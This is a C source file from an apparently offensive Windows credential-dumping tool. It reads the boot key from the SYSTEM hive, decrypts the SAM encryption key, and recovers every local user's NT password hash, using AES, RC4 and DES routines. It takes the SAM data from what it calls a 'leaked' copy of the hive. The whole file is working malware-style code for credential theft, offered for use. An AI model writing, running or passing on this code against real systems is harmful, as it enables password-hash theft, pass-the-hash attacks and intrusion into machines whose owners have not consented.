#include "sam.h"
#include <bcrypt.h>
#include <wincrypt.h>

// offreg loaded dynamically — see offreg_loader.cpp
#include "../lib/offreg.h"

// ---------------------------------------------------------------------------
// SAM internal structures
// ---------------------------------------------------------------------------

// SAM F value structure (SAM\Domains\Account "F" value)
// Contains the encrypted SAM key
#pragma pack(push, 1)
typedef struct _SAM_KEY_DATA {
    DWORD   Revision;
    DWORD   Length;
    BYTE    Salt[16];
    BYTE    Key[16];
    BYTE    CheckSum[16];
    DWORD   Reserved;
} SAM_KEY_DATA;

typedef struct _SAM_F_VALUE {
    BYTE    Padding1[8];
    DWORD   Revision;           // Offset 0x08
    BYTE    Padding2[36];
    // At offset 0x30: key data for boot key decryption
    // Layout varies by revision (2 = RC4, 3 = AES)
} SAM_F_VALUE;

// SAM V value structure (per-user "V" value)
// Offsets are relative to the start of the V data
typedef struct _SAM_V_HEADER {
    DWORD   OffsetUsername;
    DWORD   LengthUsername;
    DWORD   Padding1;
    DWORD   OffsetFullName;
    DWORD   LengthFullName;
    DWORD   Padding2;
    DWORD   OffsetComment;
    DWORD   LengthComment;
    DWORD   Padding3;
    DWORD   OffsetUserComment;
    DWORD   LengthUserComment;
    DWORD   Padding4;
    DWORD   Padding5[6];       // Misc fields
    DWORD   OffsetHomedir;
    DWORD   LengthHomedir;
    DWORD   Padding6;
    DWORD   OffsetHomedirConnect;
    DWORD   LengthHomedirConnect;
    DWORD   Padding7;
    DWORD   OffsetScriptPath;
    DWORD   LengthScriptPath;
    DWORD   Padding8;
    DWORD   OffsetProfilePath;
    DWORD   LengthProfilePath;
    DWORD   Padding9;
    DWORD   OffsetWorkstations;
    DWORD   LengthWorkstations;
    DWORD   Padding10;
    DWORD   OffsetHoursAllowed;
    DWORD   LengthHoursAllowed;
    DWORD   Padding11;
    DWORD   Padding12[3];
    DWORD   OffsetLMHash;
    DWORD   LengthLMHash;
    DWORD   Padding13;
    DWORD   OffsetNTHash;
    DWORD   LengthNTHash;
    DWORD   Padding14;
} SAM_V_HEADER;
#pragma pack(pop)

// Encrypted NT hash entry header
#pragma pack(push, 1)
typedef struct _SAM_HASH_ENTRY {
    WORD    PekID;
    WORD    Revision;       // 1 = RC4, 2 = AES
} SAM_HASH_ENTRY;

// AES variant (revision 2) — follows SAM_HASH_ENTRY
// Total structure: 4 byte header + 4 byte padding + 16 byte salt + encrypted data
typedef struct _SAM_HASH_AES {
    WORD    PekID;
    WORD    Revision;       // 2
    DWORD   DataOffset;     // offset to encrypted data (usually 4)
    BYTE    Salt[16];
    BYTE    Data[32];       // AES-CBC encrypted
} SAM_HASH_AES;
#pragma pack(pop)

// V value base offset (fixed offset where dynamic data starts)
#define SAM_V_BASE_OFFSET 0xCC

// ---------------------------------------------------------------------------
// Crypto helpers
// ---------------------------------------------------------------------------

// AES-128-CBC decrypt
static BOOL AesDecrypt(
    const BYTE* pbKey, DWORD cbKey,
    const BYTE* pbIV, DWORD cbIV,
    const BYTE* pbData, DWORD cbData,
    BYTE* pbOut, DWORD* pcbOut
)
{
    BCRYPT_ALG_HANDLE hAlg = NULL;
    BCRYPT_KEY_HANDLE hKey = NULL;
    NTSTATUS status;
    BOOL bResult = FALSE;
    BYTE iv[16];
    DWORD cbResult = 0;

    if (cbIV > 16) return FALSE;
    memcpy(iv, pbIV, cbIV);

    status = BCryptOpenAlgorithmProvider(&hAlg, BCRYPT_AES_ALGORITHM, NULL, 0);
    if (!NT_SUCCESS(status)) goto done;

    status = BCryptSetProperty(hAlg, BCRYPT_CHAINING_MODE,
        (PUCHAR)BCRYPT_CHAIN_MODE_CBC, sizeof(BCRYPT_CHAIN_MODE_CBC), 0);
    if (!NT_SUCCESS(status)) goto done;

    status = BCryptGenerateSymmetricKey(hAlg, &hKey, NULL, 0,
        (PUCHAR)pbKey, cbKey, 0);
    if (!NT_SUCCESS(status)) goto done;

    status = BCryptDecrypt(hKey, (PUCHAR)pbData, cbData, NULL,
        iv, sizeof(iv), pbOut, *pcbOut, &cbResult, 0);
    if (!NT_SUCCESS(status)) goto done;

    *pcbOut = cbResult;
    bResult = TRUE;

done:
    if (hKey) BCryptDestroyKey(hKey);
    if (hAlg) BCryptCloseAlgorithmProvider(hAlg, 0);
    return bResult;
}

// DES-ECB decrypt a single 8-byte block using a 7-byte key
static BOOL DesDecryptBlock(const BYTE* pbData, const BYTE* pb7ByteKey, BYTE* pbOut)
{
    HCRYPTPROV hProv = 0;
    HCRYPTKEY hKey = 0;
    BOOL bResult = FALSE;
    DWORD dwMode = 0;
    DWORD cbData = 0;

    // Expand 7-byte key to 8-byte DES key with parity bits
    BYTE desKey[8];
    desKey[0] = pb7ByteKey[0] >> 1;
    desKey[1] = ((pb7ByteKey[0] & 0x01) << 6) | (pb7ByteKey[1] >> 2);
    desKey[2] = ((pb7ByteKey[1] & 0x03) << 5) | (pb7ByteKey[2] >> 3);
    desKey[3] = ((pb7ByteKey[2] & 0x07) << 4) | (pb7ByteKey[3] >> 4);
    desKey[4] = ((pb7ByteKey[3] & 0x0F) << 3) | (pb7ByteKey[4] >> 5);
    desKey[5] = ((pb7ByteKey[4] & 0x1F) << 2) | (pb7ByteKey[5] >> 6);
    desKey[6] = ((pb7ByteKey[5] & 0x3F) << 1) | (pb7ByteKey[6] >> 7);
    desKey[7] = pb7ByteKey[6] & 0x7F;

    // Set parity bits
    for (int i = 0; i < 8; i++) {
        desKey[i] = (desKey[i] << 1) & 0xFE;
        // Count bits and set parity
        BYTE b = desKey[i];
        b ^= b >> 4; b ^= b >> 2; b ^= b >> 1;
        desKey[i] |= (~b) & 1;
    }

    // Import DES key using CryptoAPI
    // Key blob format: BLOBHEADER + DWORD keyLen + key data
    struct {
        BLOBHEADER hdr;
        DWORD      cbKeySize;
        BYTE       rgbKeyData[8];
    } keyBlob;

    keyBlob.hdr.bType = PLAINTEXTKEYBLOB;
    keyBlob.hdr.bVersion = CUR_BLOB_VERSION;
    keyBlob.hdr.reserved = 0;
    keyBlob.hdr.aiKeyAlg = CALG_DES;
    keyBlob.cbKeySize = 8;
    memcpy(keyBlob.rgbKeyData, desKey, 8);

    if (!CryptAcquireContextW(&hProv, NULL, MS_ENH_RSA_AES_PROV_W, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
        goto done;

    if (!CryptImportKey(hProv, (BYTE*)&keyBlob, sizeof(keyBlob), 0, 0, &hKey))
        goto done;

    // Set ECB mode
    dwMode = CRYPT_MODE_ECB;
    CryptSetKeyParam(hKey, KP_MODE, (BYTE*)&dwMode, 0);

    memcpy(pbOut, pbData, 8);
    cbData = 8;
    if (!CryptDecrypt(hKey, 0, FALSE, 0, pbOut, &cbData))
        goto done;

    bResult = TRUE;

done:
    if (hKey) CryptDestroyKey(hKey);
    if (hProv) CryptReleaseContext(hProv, 0);
    return bResult;
}

// RID to two 7-byte DES keys (used for final NT hash decryption)
static void RidToDesKeys(DWORD dwRid, BYTE key1[7], BYTE key2[7])
{
    BYTE r[4];
    r[0] = (BYTE)(dwRid & 0xFF);
    r[1] = (BYTE)((dwRid >> 8) & 0xFF);
    r[2] = (BYTE)((dwRid >> 16) & 0xFF);
    r[3] = (BYTE)((dwRid >> 24) & 0xFF);

    key1[0] = r[0]; key1[1] = r[1]; key1[2] = r[2]; key1[3] = r[3];
    key1[4] = r[0]; key1[5] = r[1]; key1[6] = r[2];

    key2[0] = r[3]; key2[1] = r[0]; key2[2] = r[1]; key2[3] = r[2];
    key2[4] = r[3]; key2[5] = r[0]; key2[6] = r[1];
}

// MD5 hash
static BOOL Md5Hash(const BYTE* pbData, DWORD cbData, BYTE bHash[16])
{
    HCRYPTPROV hProv = 0;
    HCRYPTHASH hHash = 0;
    BOOL bResult = FALSE;
    DWORD cbHash = 16;

    if (!CryptAcquireContextW(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
        return FALSE;
    if (!CryptCreateHash(hProv, CALG_MD5, 0, 0, &hHash)) goto done;
    if (!CryptHashData(hHash, pbData, cbData, 0)) goto done;
    if (!CryptGetHashParam(hHash, HP_HASHVAL, bHash, &cbHash, 0)) goto done;
    bResult = TRUE;
done:
    if (hHash) CryptDestroyHash(hHash);
    if (hProv) CryptReleaseContext(hProv, 0);
    return bResult;
}

// ---------------------------------------------------------------------------
// Extract boot key from SYSTEM hive
// ---------------------------------------------------------------------------

BOOL ExtractBootKey(BYTE bBootKey[16])
{
    BYTE rawKey[16] = { 0 };
    HKEY hSystem = NULL;

    // Open SYSTEM hive
    if (RegOpenKeyExW(HKEY_LOCAL_MACHINE, L"SYSTEM", 0, KEY_READ, &hSystem) != ERROR_SUCCESS) {
        LOG_ERR("Failed to open HKLM\\SYSTEM");
        return FALSE;
    }

    // Read class names from the 4 boot key source keys: JD, Skew1, GBG, Data
    int rawIdx = 0;
    for (int i = 0; i < 4; i++) {
        HKEY hSub = NULL;
        if (RegOpenKeyExW(hSystem, BOOT_KEY_SOURCES[i], 0, KEY_READ, &hSub) != ERROR_SUCCESS) {
            LOG_ERR("Failed to open boot key source: %S", BOOT_KEY_SOURCES[i]);
            RegCloseKey(hSystem);
            return FALSE;
        }

        // The class name contains hex-encoded key material
        WCHAR wszClass[64] = { 0 };
        DWORD cbClass = 64;
        RegQueryInfoKeyW(hSub, wszClass, &cbClass, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL, NULL);
        RegCloseKey(hSub);

        // Convert hex string to bytes
        for (DWORD j = 0; j < cbClass && rawIdx < 16; j += 2) {
            WCHAR hex[3] = { wszClass[j], wszClass[j + 1], 0 };
            rawKey[rawIdx++] = (BYTE)wcstoul(hex, NULL, 16);
        }
    }

    RegCloseKey(hSystem);

    // Apply permutation
    for (int i = 0; i < 16; i++) {
        bBootKey[i] = rawKey[BOOT_KEY_PERM[i]];
    }

    LOG_OK("Boot key extracted");
    LOG_HEX("Boot Key", bBootKey, 16);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Decrypt SAM encryption key from F value
// ---------------------------------------------------------------------------

BOOL DecryptSAMKey(const BYTE bBootKey[16], const BYTE* pbF, DWORD cbF, BYTE bSamKey[16])
{
    if (cbF < 0x70) {
        LOG_ERR("F value too short: %u bytes", cbF);
        return FALSE;
    }

    // Check revision at offset 0x68
    DWORD dwRevision = *(DWORD*)(pbF + 0x68);
    LOG_INFO("SAM key revision: %u", dwRevision);

    if (dwRevision == 3) {
        // AES-128-CBC decryption (Windows 10+)
        // Salt at offset 0x78 (16 bytes)
        // Encrypted key at offset 0x88 (variable length)
        const BYTE* pbSalt = pbF + 0x78;
        const BYTE* pbEnc = pbF + 0x88;
        DWORD cbEnc = cbF - 0x88;
        if (cbEnc < 32) {
            LOG_ERR("Encrypted SAM key too short");
            return FALSE;
        }

        BYTE decrypted[64];
        DWORD cbDecrypted = sizeof(decrypted);

        if (!AesDecrypt(bBootKey, 16, pbSalt, 16, pbEnc, cbEnc > 32 ? 32 : cbEnc,
            decrypted, &cbDecrypted))
        {
            LOG_ERR("AES decrypt of SAM key failed");
            return FALSE;
        }

        memcpy(bSamKey, decrypted, 16);
    }
    else if (dwRevision == 2) {
        // RC4 (legacy — Windows 7/8)
        // MD5(boot_key + salt) → RC4 key → decrypt
        const BYTE* pbSalt = pbF + 0x70;  // 16 bytes
        const BYTE* pbEnc = pbF + 0x80;   // 32 bytes

        BYTE md5Input[64];
        DWORD md5Len = 0;
        memcpy(md5Input + md5Len, bBootKey, 16);     md5Len += 16;
        // Interleave with the QWERTY/digit constant strings
        static const char aqwerty[] = "!@#$%^&*()qwertyUIOPAzxcvbnmQQQQQQQQQQQQ)(*@&%";
        static const char anum[] = "0123456789012345678901234567890123456789";
        memcpy(md5Input + md5Len, aqwerty, 11);      md5Len += 11;
        memcpy(md5Input + md5Len, pbSalt, 16);       md5Len += 16;
        memcpy(md5Input + md5Len, anum, 11);          md5Len += 11;

        BYTE md5Hash[16];
        if (!Md5Hash(md5Input, md5Len, md5Hash)) {
            LOG_ERR("MD5 hash failed for RC4 key derivation");
            return FALSE;
        }

        // RC4 decrypt using CryptoAPI
        HCRYPTPROV hProv = 0;
        HCRYPTKEY hKey = 0;
        struct {
            BLOBHEADER hdr;
            DWORD cbKeySize;
            BYTE rgbKeyData[16];
        } keyBlob;

        keyBlob.hdr.bType = PLAINTEXTKEYBLOB;
        keyBlob.hdr.bVersion = CUR_BLOB_VERSION;
        keyBlob.hdr.reserved = 0;
        keyBlob.hdr.aiKeyAlg = CALG_RC4;
        keyBlob.cbKeySize = 16;
        memcpy(keyBlob.rgbKeyData, md5Hash, 16);

        if (!CryptAcquireContextW(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
            return FALSE;
        if (!CryptImportKey(hProv, (BYTE*)&keyBlob, sizeof(keyBlob), 0, 0, &hKey)) {
            CryptReleaseContext(hProv, 0);
            return FALSE;
        }

        BYTE decrypted[32];
        DWORD cbDecrypted = 32;
        memcpy(decrypted, pbEnc, 32);
        CryptDecrypt(hKey, 0, TRUE, 0, decrypted, &cbDecrypted);

        CryptDestroyKey(hKey);
        CryptReleaseContext(hProv, 0);

        memcpy(bSamKey, decrypted, 16);
    }
    else {
        LOG_ERR("Unknown SAM key revision: %u", dwRevision);
        return FALSE;
    }

    LOG_OK("SAM encryption key decrypted");
    LOG_HEX("SAM Key", bSamKey, 16);
    return TRUE;
}

// ---------------------------------------------------------------------------
// Decrypt individual user's NT hash
// ---------------------------------------------------------------------------

BOOL DecryptNTHash(const BYTE bSamKey[16], DWORD dwRid, const BYTE* pbV, DWORD cbV, BYTE bNTHash[16])
{
    // Parse V value to find NT hash — entry 13 in the V header
    // Each entry is {DWORD offset, DWORD length, DWORD unknown} = 12 bytes
    // Entry 13 is at byte offset 13*12 = 156
    if (cbV < 164) {  // Need at least 156 + 8 bytes for entry 13
        LOG_ERR("V value too short for RID %u", dwRid);
        return FALSE;
    }

    DWORD dwNTOffset = *(DWORD*)(pbV + 156) + SAM_V_BASE_OFFSET;
    DWORD dwNTLength = *(DWORD*)(pbV + 160);

    if (dwNTLength == 0) {
        LOG_WARN("RID %u: No NT hash present (empty password or disabled)", dwRid);
        return FALSE;
    }

    if (dwNTOffset + dwNTLength > cbV) {
        LOG_ERR("RID %u: NT hash extends beyond V value", dwRid);
        return FALSE;
    }

    const BYTE* pbNTEnc = pbV + dwNTOffset;

    // Check hash revision
    SAM_HASH_ENTRY* pHash = (SAM_HASH_ENTRY*)pbNTEnc;
    BYTE intermediate[32];
    DWORD cbEncData = dwNTLength - sizeof(SAM_HASH_ENTRY);
    const BYTE* pbEncData = pbNTEnc + sizeof(SAM_HASH_ENTRY);

    LOG_INFO("RID %u: hash revision=%u, total_len=%u, enc_len=%u",
        dwRid, pHash->Revision, dwNTLength, cbEncData);

    if (pHash->Revision == 2) {
        // AES encrypted hash (Windows 10+)
        // Format after 4-byte header: may have salt or may be direct AES
        if (cbEncData >= 36) {
            // Long format: 16-byte salt + encrypted data
            const BYTE* pSalt = pbEncData;
            const BYTE* pEnc = pbEncData + 16;
            DWORD cbEnc = cbEncData - 16;
            DWORD cbDec = sizeof(intermediate);
            if (!AesDecrypt(bSamKey, 16, pSalt, 16, pEnc, cbEnc, intermediate, &cbDec)) {
                LOG_ERR("RID %u: AES decrypt (long format) failed", dwRid);
                return FALSE;
            }
        } else if (cbEncData >= 20) {
            // Short format: 4 bytes padding + 16 bytes encrypted with SAM key
            // Use MD5(SAM_key + RID + "NTPASSWORD\0") as RC4 key (same as rev 1)
            static const char ntpw[] = "NTPASSWORD\0";
            BYTE md5In[64];
            DWORD md5Len = 0;
            BYTE ridBytes[4];
            *(DWORD*)ridBytes = dwRid;

            memcpy(md5In + md5Len, bSamKey, 16);  md5Len += 16;
            memcpy(md5In + md5Len, ridBytes, 4);   md5Len += 4;
            memcpy(md5In + md5Len, ntpw, 11);      md5Len += 11;

            BYTE rc4Key[16];
            if (!Md5Hash(md5In, md5Len, rc4Key)) return FALSE;

            HCRYPTPROV hProv = 0;
            HCRYPTKEY hKey = 0;
            struct { BLOBHEADER hdr; DWORD cbKeySize; BYTE rgbKeyData[16]; } keyBlob;
            keyBlob.hdr.bType = PLAINTEXTKEYBLOB;
            keyBlob.hdr.bVersion = CUR_BLOB_VERSION;
            keyBlob.hdr.reserved = 0;
            keyBlob.hdr.aiKeyAlg = CALG_RC4;
            keyBlob.cbKeySize = 16;
            memcpy(keyBlob.rgbKeyData, rc4Key, 16);

            if (!CryptAcquireContextW(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
                return FALSE;
            if (!CryptImportKey(hProv, (BYTE*)&keyBlob, sizeof(keyBlob), 0, 0, &hKey)) {
                CryptReleaseContext(hProv, 0);
                return FALSE;
            }

            DWORD cbDec = cbEncData;
            memcpy(intermediate, pbEncData, cbEncData);
            CryptDecrypt(hKey, 0, TRUE, 0, intermediate, &cbDec);
            CryptDestroyKey(hKey);
            CryptReleaseContext(hProv, 0);
        } else {
            LOG_ERR("RID %u: hash data too short (%u bytes)", dwRid, cbEncData);
            return FALSE;
        }
    }
    else if (pHash->Revision == 1) {
        // RC4 + DES (legacy)
        // MD5(samKey + RID + NTPASSWORD_constant) → RC4 → DES
        static const char ntpw[] = "NTPASSWORD\0";
        BYTE md5In[64];
        DWORD md5Len = 0;
        BYTE ridBytes[4];
        *(DWORD*)ridBytes = dwRid;

        memcpy(md5In + md5Len, bSamKey, 16);  md5Len += 16;
        memcpy(md5In + md5Len, ridBytes, 4);   md5Len += 4;
        memcpy(md5In + md5Len, ntpw, 11);      md5Len += 11;

        BYTE rc4Key[16];
        if (!Md5Hash(md5In, md5Len, rc4Key)) return FALSE;

        // RC4 decrypt
        HCRYPTPROV hProv = 0;
        HCRYPTKEY hKey = 0;
        struct {
            BLOBHEADER hdr;
            DWORD cbKeySize;
            BYTE rgbKeyData[16];
        } keyBlob;

        keyBlob.hdr.bType = PLAINTEXTKEYBLOB;
        keyBlob.hdr.bVersion = CUR_BLOB_VERSION;
        keyBlob.hdr.reserved = 0;
        keyBlob.hdr.aiKeyAlg = CALG_RC4;
        keyBlob.cbKeySize = 16;
        memcpy(keyBlob.rgbKeyData, rc4Key, 16);

        if (!CryptAcquireContextW(&hProv, NULL, NULL, PROV_RSA_AES, CRYPT_VERIFYCONTEXT))
            return FALSE;
        if (!CryptImportKey(hProv, (BYTE*)&keyBlob, sizeof(keyBlob), 0, 0, &hKey)) {
            CryptReleaseContext(hProv, 0);
            return FALSE;
        }

        DWORD cbDec = 16;
        memcpy(intermediate, pbNTEnc + 4, 16);  // Skip 4-byte header
        CryptDecrypt(hKey, 0, TRUE, 0, intermediate, &cbDec);
        CryptDestroyKey(hKey);
        CryptReleaseContext(hProv, 0);
    }
    else {
        LOG_ERR("RID %u: Unknown hash revision: %u", dwRid, pHash->Revision);
        return FALSE;
    }

    // Final DES-ECB decryption using RID-derived keys
    BYTE desKey1[7], desKey2[7];
    RidToDesKeys(dwRid, desKey1, desKey2);

    if (!DesDecryptBlock(intermediate, desKey1, bNTHash) ||
        !DesDecryptBlock(intermediate + 8, desKey2, bNTHash + 8))
    {
        LOG_ERR("RID %u: DES decrypt failed", dwRid);
        return FALSE;
    }

    return TRUE;
}

// ---------------------------------------------------------------------------
// Full SAM dump using offline registry
// ---------------------------------------------------------------------------

BOOL DumpSAMHashes(const WCHAR* wszSAMPath, PSAM_DUMP_RESULT pResult)
{
    ORHKEY hSAM = NULL;
    DWORD dwResult;

    memset(pResult, 0, sizeof(SAM_DUMP_RESULT));

    // Load offreg.dll dynamically
    if (!LoadOffreg()) {
        LOG_ERR("offreg.dll not available — cannot parse SAM hive");
        return FALSE;
    }

    LOG_INFO("Opening SAM hive: %S", wszSAMPath);

    // Extract boot key from live SYSTEM hive
    if (!ExtractBootKey(pResult->bBootKey)) {
        LOG_ERR("Failed to extract boot key");
        return FALSE;
    }

    // Diagnostic: log size and first bytes so we can tell if the leaked file
    // actually looks like a SAM hive ("regf" magic at offset 0).
    {
        HANDLE hDiag = CreateFileW(wszSAMPath, GENERIC_READ,
            FILE_SHARE_READ | FILE_SHARE_WRITE | FILE_SHARE_DELETE,
            NULL, OPEN_EXISTING, 0, NULL);
        if (hDiag != INVALID_HANDLE_VALUE) {
            LARGE_INTEGER li = { 0 };
            GetFileSizeEx(hDiag, &li);
            BYTE hdr[16] = { 0 };
            DWORD got = 0;
            ReadFile(hDiag, hdr, sizeof(hdr), &got, NULL);
            LOG_INFO("Leaked file size: %lld bytes; first 8 bytes: %02X %02X %02X %02X %02X %02X %02X %02X (%c%c%c%c)",
                li.QuadPart,
                hdr[0], hdr[1], hdr[2], hdr[3],
                hdr[4], hdr[5], hdr[6], hdr[7],
                (hdr[0]>=32 && hdr[0]<127)?hdr[0]:'.',
                (hdr[1]>=32 && hdr[1]<127)?hdr[1]:'.',
                (hdr[2]>=32 && hdr[2]<127)?hdr[2]:'.',
                (hdr[3]>=32 && hdr[3]<127)?hdr[3]:'.');
            CloseHandle(hDiag);
        }
    }

    // Open SAM hive with offline registry
    dwResult = OROpenHive(wszSAMPath, &hSAM);
    if (dwResult != ERROR_SUCCESS) {
        LOG_ERR("OROpenHive failed: %u", dwResult);
        return FALSE;
    }

    // Read F value from SAM\Domains\Account
    ORHKEY hDomain = NULL;
    dwResult = OROpenKey(hSAM, SAM_DOMAIN_PATH, &hDomain);
    if (dwResult != ERROR_SUCCESS) {
        LOG_ERR("Failed to open SAM\\Domains\\Account: %u", dwResult);
        ORCloseHive(hSAM);
        return FALSE;
    }

    BYTE fValue[1024];
    DWORD cbF = sizeof(fValue);
    DWORD dwType;
    dwResult = ORGetValue(hDomain, NULL, L"F", &dwType, fValue, &cbF);
    ORCloseKey(hDomain);

    if (dwResult != ERROR_SUCCESS) {
        LOG_ERR("Failed to read F value: %u", dwResult);
        ORCloseHive(hSAM);
        return FALSE;
    }

    LOG_INFO("F value: %u bytes, type: %u", cbF, dwType);

    // Decrypt SAM key
    BYTE samKey[16];
    if (!DecryptSAMKey(pResult->bBootKey, fValue, cbF, samKey)) {
        ORCloseHive(hSAM);
        return FALSE;
    }

    // Enumerate users under SAM\Domains\Account\Users
    ORHKEY hUsers = NULL;
    dwResult = OROpenKey(hSAM, SAM_USERS_PATH, &hUsers);
    if (dwResult != ERROR_SUCCESS) {
        LOG_ERR("Failed to open Users key: %u", dwResult);
        ORCloseHive(hSAM);
        return FALSE;
    }

    DWORD dwSubKeys = 0;
    ORQueryInfoKey(hUsers, NULL, NULL, &dwSubKeys, NULL, NULL, NULL, NULL, NULL, NULL, NULL);

    LOG_INFO("Found %u user subkeys", dwSubKeys);

    for (DWORD i = 0; i < dwSubKeys && pResult->dwUserCount < MAX_SAM_USERS; i++) {
        WCHAR wszKeyName[64];
        DWORD cbKeyName = 64;

        dwResult = OREnumKey(hUsers, i, wszKeyName, &cbKeyName, NULL, NULL, NULL);
        if (dwResult != ERROR_SUCCESS) continue;

        // Skip "Names" subkey
        if (_wcsicmp(wszKeyName, L"Names") == 0) continue;

        // Key name is hex RID (e.g., "000001F4" = 500 = Administrator)
        DWORD dwRid = wcstoul(wszKeyName, NULL, 16);
        if (dwRid == 0) continue;

        // Open user key and read V value
        ORHKEY hUser = NULL;
        dwResult = OROpenKey(hUsers, wszKeyName, &hUser);
        if (dwResult != ERROR_SUCCESS) continue;

        BYTE vValue[4096];
        DWORD cbV = sizeof(vValue);
        dwResult = ORGetValue(hUser, NULL, L"V", &dwType, vValue, &cbV);
        ORCloseKey(hUser);

        if (dwResult != ERROR_SUCCESS || cbV < sizeof(SAM_V_HEADER)) continue;

        SAM_USER_ENTRY* pUser = &pResult->Users[pResult->dwUserCount];
        pUser->dwRid = dwRid;

        // Extract username from V value
        // V header is 17 entries of {DWORD offset, DWORD length, DWORD unknown}
        // Entry 1 = username (at byte offset 12 in V value)
        // Offsets are relative and need SAM_V_BASE_OFFSET added
        DWORD dwNameOff = *(DWORD*)(vValue + 12) + SAM_V_BASE_OFFSET;
        DWORD dwNameLen = *(DWORD*)(vValue + 16);
        if (dwNameOff + dwNameLen <= cbV && dwNameLen < sizeof(pUser->wszUsername)) {
            memcpy(pUser->wszUsername, vValue + dwNameOff, dwNameLen);
            pUser->wszUsername[dwNameLen / sizeof(WCHAR)] = L'\0';
        }

        // NT hash is at entry 13 (byte offset 13*12 = 156)
        DWORD dwNTEntryOff = *(DWORD*)(vValue + 156);
        DWORD dwNTEntryLen = *(DWORD*)(vValue + 160);

        // Decrypt NT hash — pass the entry offset info via the V value
        pUser->bHashValid = DecryptNTHash(samKey, dwRid, vValue, cbV, pUser->bNTHash);

        if (pUser->bHashValid) {
            LOG_OK("RID %u (%S): NT hash decrypted", dwRid, pUser->wszUsername);
            LOG_HEX("  NT Hash", pUser->bNTHash, 16);
        } else {
            LOG_WARN("RID %u (%S): No hash or decrypt failed", dwRid, pUser->wszUsername);
        }

        pResult->dwUserCount++;
    }

    ORCloseKey(hUsers);
    ORCloseHive(hSAM);

    LOG_OK("SAM dump complete: %u users enumerated", pResult->dwUserCount);
    return TRUE;
}
